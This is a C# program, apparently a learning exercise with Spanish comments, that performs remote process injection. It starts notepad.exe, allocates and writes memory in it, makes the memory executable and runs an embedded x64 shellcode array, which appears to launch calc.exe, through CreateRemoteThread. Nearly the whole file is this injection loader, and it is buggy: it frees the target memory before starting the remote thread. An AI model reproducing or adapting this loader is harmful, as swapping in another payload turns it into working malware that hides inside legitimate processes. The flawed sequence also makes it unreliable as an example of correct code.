using System; 
using System.ComponentModel;
using System.Diagnostics;
using System.Runtime.InteropServices; 
using System.Security.Cryptography;
using System.Threading; 

class Program
{
    // Definir la firma del delegado 
    delegate void ThreadProcDelegate(IntPtr param);

    // Importar la función de la DLL kernel32.dll.
    [DllImport("kernel32.dll")]
    public static extern IntPtr VirtualAlloc(IntPtr lpAddress, 
                                             uint dwSize, 
                                             uint flAllocationType, 
                                             uint flProtect);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr OpenProcess(uint dwDesiredAccess,
                                    bool bInheritHandle,
                                    int dwProcessId);
    
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool VirtualFreeEx(IntPtr hProcess, IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CloseHandle(IntPtr hObject);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool GetExitCodeThread(IntPtr hThread, out uint lpExitCode);


    [DllImport("kernel32.dll")]
    static extern IntPtr CreateThread(IntPtr lpThreadAttributes, 
                                      uint dwStackSize, 
                                      ThreadProcDelegate lpStartAddress, 
                                      IntPtr lpParameter, 
                                      uint dwCreationFlags, 
                                      out uint lpThreadId);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr VirtualAllocEx(
        IntPtr hProcess,
        IntPtr lpAddress,
        UIntPtr dwSize,
        uint flAllocationType,
        uint flProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualProtectEx(
    IntPtr hProcess, IntPtr lpAddress, UIntPtr dwSize,
    uint flNewProtect, out uint lpflOldProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool WriteProcessMemory(
        IntPtr hProcess,           
        IntPtr lpBaseAddress,      
        byte[] lpBuffer,           
        UIntPtr nSize,              
        out UIntPtr lpNumberOfBytesWritten); 

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr CreateRemoteThread(
    IntPtr hProcess,
    IntPtr lpThreadAttributes,
    UIntPtr dwStackSize,
    IntPtr lpStartAddress,
    IntPtr lpParameter,
    uint dwCreationFlags,
    out uint lpThreadId);

    



    // --- Constantes ---
    private const uint MEM_COMMIT = 0x00001000;
    private const uint MEM_RESERVE = 0x00002000;
    private const uint MEM_RELEASE = 0x00008000;

    private const uint PAGE_NOACCESS = 0x01;
    private const uint PAGE_READWRITE = 0x04;

    const uint PAGE_EXECUTE_READWRITE = 0x40;
    const uint PROCESS_QUERY_INFORMATION = 0x0400;
    const uint PROCESS_VM_READ = 0x0010;
    const uint PROCESS_VM_EXECUTE = 0x0010;
    const uint PROCESS_VM_WRITE = 0x0020;
    const uint PROCESS_VM_OPERATION = 0x0008;
    const uint PROCESS_CREATE_THREAD = 0x0002;    

    static void Main()
    {
        // Crear un nuevo hilo con el método 
        ThreadProcDelegate delegado = new ThreadProcDelegate(MiMetodo);

        uint threadId;
        CreateThread(IntPtr.Zero, 0, delegado, IntPtr.Zero, 0, out threadId);
        // Llamada a CreateThread para crear el hilo
    }
    
    static void MiMetodo(IntPtr param)
    {
        // El shellcode
        byte[] shellcode = new byte[296] {0xfc,0x48,0x83,0xe4,0xf0,0xe8,
0xc0,0x00,0x00,0x00,0x41,0x51,0x41,0x50,0x52,0x51,0x56,0x48,
0x31,0xd2,0x65,0x48,0x8b,0x52,0x60,0x48,0x8b,0x52,0x18,0x48,
0x8b,0x52,0x20,0x48,0x8b,0x72,0x50,0x48,0x0f,0xb7,0x4a,0x4a,
0x4d,0x31,0xc9,0x48,0x31,0xc0,0xac,0x3c,0x61,0x7c,0x02,0x2c,
0x20,0x41,0xc1,0xc9,0x0d,0x41,0x01,0xc1,0xe2,0xed,0x52,0x41,
0x51,0x48,0x8b,0x52,0x20,0x8b,0x42,0x3c,0x48,0x01,0xd0,0x8b,
0x80,0x88,0x00,0x00,0x00,0x48,0x85,0xc0,0x74,0x67,0x48,0x01,
0xd0,0x50,0x8b,0x48,0x18,0x44,0x8b,0x40,0x20,0x49,0x01,0xd0,
0xe3,0x56,0x48,0xff,0xc9,0x41,0x8b,0x34,0x88,0x48,0x01,0xd6,
0x4d,0x31,0xc9,0x48,0x31,0xc0,0xac,0x41,0xc1,0xc9,0x0d,0x41,
0x01,0xc1,0x38,0xe0,0x75,0xf1,0x4c,0x03,0x4c,0x24,0x08,0x45,
0x39,0xd1,0x75,0xd8,0x58,0x44,0x8b,0x40,0x24,0x49,0x01,0xd0,
0x66,0x41,0x8b,0x0c,0x48,0x44,0x8b,0x40,0x1c,0x49,0x01,0xd0,
0x41,0x8b,0x04,0x88,0x48,0x01,0xd0,0x41,0x58,0x41,0x58,0x5e,
0x59,0x5a,0x41,0x58,0x41,0x59,0x41,0x5a,0x48,0x83,0xec,0x20,
0x41,0x52,0xff,0xe0,0x58,0x41,0x59,0x5a,0x48,0x8b,0x12,0xe9,
0x57,0xff,0xff,0xff,0x5d,0x48,0xba,0x01,0x00,0x00,0x00,0x00,
0x00,0x00,0x00,0x48,0x8d,0x8d,0x01,0x01,0x00,0x00,0x41,0xba,
0x31,0x8b,0x6f,0x87,0xff,0xd5,0xbb,0x9b,0xdb,0x31,0xf0,0x41,
0xba,0xa6,0x95,0xbd,0x9d,0xff,0xd5,0x48,0x83,0xc4,0x28,0x3c,
0x06,0x7c,0x0a,0x80,0xfb,0xe0,0x75,0x05,0xbb,0x47,0x13,0x72,
0x6f,0x6a,0x00,0x59,0x41,0x89,0xda,0xff,0xd5,0x43,0x3a,0x5c,
0x57,0x69,0x6e,0x64,0x6f,0x77,0x73,0x5c,0x53,0x79,0x73,0x74,
0x65,0x6d,0x33,0x32,0x5c,0x63,0x61,0x6c,0x63,0x2e,0x65,0x78,
0x65,0x00};





        var proc = Process.Start("notepad.exe");
        Console.WriteLine($"PID: {proc.Id}");
        Console.WriteLine($"Count: {proc.HandleCount}");        
        Console.WriteLine($"App 64-bit: {Environment.Is64BitProcess}");
        //IntPtr handle = proc.Handle;
        //Console.WriteLine($"HANDLE: 0x{handle.ToInt64():X}");


        
        //IntPtr handle = OpenProcess(
        //                PROCESS_VM_READ | PROCESS_VM_OPERATION, 
        //                false,
        //                proc.Id);
        //if (handle == IntPtr.Zero)
        //{
        //   Console.WriteLine($"Error: {Marshal.GetLastWin32Error()}");
        //  return;
        //}

        //Console.WriteLine($"PID: {proc.Id}");        
        //Console.WriteLine($"HANDLE: 0x{handle.ToInt64():X}");

        //uint size = 1024;
        //IntPtr address = VirtualAlloc(IntPtr.Zero, size, 0x1000, 0x40);
        //if (address != IntPtr.Zero)
        //{
        //    Console.WriteLine("Dirección de memoria asignada: " + address.ToString("X"));
        //}
        //else
        //{
        //    Console.WriteLine("Error al asignar memoria");
        //}

        // 1) HANDLE con TODOS los permisos necesarios
        IntPtr h = OpenProcess(
            PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
            PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
            false, proc.Id);

        if (h == IntPtr.Zero)
        {
            Console.WriteLine($"OpenProcess error: {Marshal.GetLastWin32Error()}");
            return;
        }
        Console.WriteLine($"HANDLE: 0x{h.ToInt64():X}");


        // 2) Reservar memoria EJECUTABLE
        IntPtr block = ReserveAndCommit(h, 0x1000, executable: false);
        Console.WriteLine($"Address: 0x{block.ToInt64():X}");
        
        // test en memoria 
        //WriteBytes(h, block, new byte[] { 0x90, 0x90, 0xC3, 0xC3, 0xC3, 0xC3, 0xC3, 0xC3, 0xC3, 0xC3 });

        // 3) Copiar el shellcode
        WriteBytes(h, block, shellcode);
        

        // Modificando el permiso
        VirtualProtectEx(h, block, (UIntPtr)(uint)shellcode.Length,
                 PAGE_EXECUTE_READWRITE, out _);

        // comprobar Memoria
        bool success = VirtualFreeEx(h, block, UIntPtr.Zero, MEM_RELEASE);
        Console.WriteLine($"EL estado de memoria: {success}");

        // Ejecutarlo
        IntPtr hThread = CreateRemoteThread(
            h,
            IntPtr.Zero,
            UIntPtr.Zero,
            block,
            IntPtr.Zero,
            0,
            out uint tid);

        if (hThread == IntPtr.Zero)
        {
            int err = Marshal.GetLastWin32Error();
            Console.WriteLine($" 1 CreateRemoteThread falló. Error = {err} (0x{err:X})");
        }
        else
        {
            Console.WriteLine($" 0 Hilo remoto creado");
            Console.WriteLine($"   HANDLE = 0x{hThread.ToInt64():X}   TID = {tid}");
        }

        Thread.Sleep(6000);
        if (hThread != IntPtr.Zero) { CloseHandle(hThread); }


        if (block != IntPtr.Zero)
        {
            VirtualFreeEx(h, block, UIntPtr.Zero, MEM_RELEASE);
        }

        CloseHandle(h);

    }
    public static IntPtr ReserveAndCommit(IntPtr hProcess, int size,
                                          bool executable = true)
    {
        uint protect = executable ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;

        // lpAddress = IntPtr.Zero -> el sistema elige la dirección.
        IntPtr addr = VirtualAllocEx(
            hProcess,
            IntPtr.Zero,
            (UIntPtr)(uint)size,
            MEM_COMMIT | MEM_RESERVE,
            protect);

        if (addr == IntPtr.Zero)
            throw new Win32Exception(Marshal.GetLastWin32Error(),
                "VirtualAllocEx falló");

        return addr;
    }
    public static void WriteWithProtection(IntPtr hProcess, IntPtr address,
                                       byte[] data, uint newProtect = PAGE_READWRITE)
    {
        if (!VirtualProtectEx(hProcess, address, (UIntPtr)(uint)data.Length,
                              newProtect, out uint oldProtect))
            throw new Win32Exception(Marshal.GetLastWin32Error(), "VirtualProtectEx falló");

        try
        {
            WriteBytes(hProcess, address, data);
        }
        finally
        {
            // Restaurar protección original (no lanzar si falla)
            VirtualProtectEx(hProcess, address, (UIntPtr)(uint)data.Length,
                             oldProtect, out _);
        }
    }
    public static void WriteBytes(IntPtr hProcess, IntPtr address, byte[] data)
    {

        if (!WriteProcessMemory(
                hProcess, address, data,
                (UIntPtr)(uint)data.Length,
                out UIntPtr written))
        {
            throw new Win32Exception(Marshal.GetLastWin32Error(),
                "WriteProcessMemory falló");
        }

        if ((ulong)written != (ulong)data.Length)
            throw new InvalidOperationException(
                $"Escritos {written} de {data.Length} bytes (escritura parcial).");

    }
}